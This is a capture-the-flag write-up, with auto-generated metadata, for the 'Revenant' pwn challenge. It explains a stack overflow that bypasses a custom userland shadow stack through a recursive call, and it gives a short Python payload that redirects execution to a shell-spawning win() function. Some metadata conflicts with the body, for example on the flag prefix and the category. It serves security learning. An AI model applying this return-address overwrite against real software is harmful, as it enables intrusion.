---
title: "Revenant"
contest: "midnightctf2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_stack"
tags:
  - "Pwn"
  - "Difficulty"
  - "Medium"
  - "Flag"
  - "MCTF"
  - "Wh4t_w4s_th4t_1d3a_t0_Cr3ate_a_userl4nd_sh4dow_st4ck"
attack_chain: "checksec: No PIE, No canary, Full RELRO, NX enabled → [inner play's frame] → Enter outer `play()`, trigger option 4 for recursion"
key_payload: "CTF{Wh4t_w4s_th4t_1d3a_t0_Cr3ate_a_userl4nd_sh4dow_st4ck??}"
one_liner: "Revenant"
lesson: "- **Userland shadow stacks aren't hardware shadow stacks** — a real CET shadow stack can't be bypassed this way
- **Protection gaps in recursive calls** — the unprotected caller is the weak link
- **Overflow reach matters** — 128 bytes into 32-byte buffer gives 96 bytes of overflow, enough to reach the caller's frame"
quality: "medium"
full_path: "midnightctf2026-writeups-Revenant.full.md"
meta_path: "midnightctf2026-writeups-Revenant.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Revenant"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 3
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/midnightctf2026-writeups/blob/main/pwn/revenant/README.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（midnightctf2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: midnightctf2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Revenant

# Revenant

**Category:** Pwn | **Difficulty:** Medium | **Flag:** `MCTF{Wh4t_w4s_th4t_1d3a_t0_Cr3ate_a_userl4nd_sh4dow_st4ck??}`

## TL;DR
A buffer overflow in a game binary is "protected" by a custom userland shadow stack. By triggering a recursive call through the game's "die and restart" feature, we overflow past the inner function's frame into the unprotected caller's frame, bypassing the shadow stack entirely.

## What We're Given
- A binary `game` with full source code
- A custom shadow stack implementation that stores and validates return addresses
- A `win()` function that spawns a shell

```
checksec: No PIE, No canary, Full RELRO, NX enabled
```

## The Vulnerability

**Bug 1: Buffer overflow.** In `play()`, option 1 reads 128 bytes into a 32-byte buffer.

**Bug 2: Unprotected recursive caller.** `do_reset()` calls `play()` recursively but has no shadow stack protection itself.

The shadow stack only validates `play()`'s return address. But the overflow reaches into `do_reset()`'s frame:

```
[inner play's frame]
  rbp+0x08: ret addr → do_reset  (shadow stack checks THIS)
  rbp+0x18: do_reset ret addr    (NOT checked!)
```

We keep the legitimate return address so the shadow stack passes, then overwrite `do_reset`'s return address with `win()`.

## The Exploit

```python
payload = b'0'.ljust(0x30, b'A')      # fill buf up to saved rbp
payload += p64(0x405000)               # fake saved rbp
payload += p64(ret_to_do_reset)        # keep correct ret for shadow stack
payload += p64(0x405000)               # do_reset's saved rbp
payload += p64(win)                    # do_reset returns to win!
```

1. Enter outer `play()`, trigger option 4 for recursion
2. In inner `play()`, trigger option 1 for the overflow
3. Send payload, then exit inner `play()` cleanly
4. Shadow stack check passes → `do_reset` returns to `win()` → shell

## Key Takeaways
- **Userland shadow stacks aren't hardware shadow stacks** — a real CET shadow stack can't be bypassed this way
- **Protection gaps in recursive calls** — the unprotected caller is the weak link
- **Overflow reach matters** — 128 bytes into 32-byte buffer gives 96 bytes of overflow, enough to reach the caller's frame
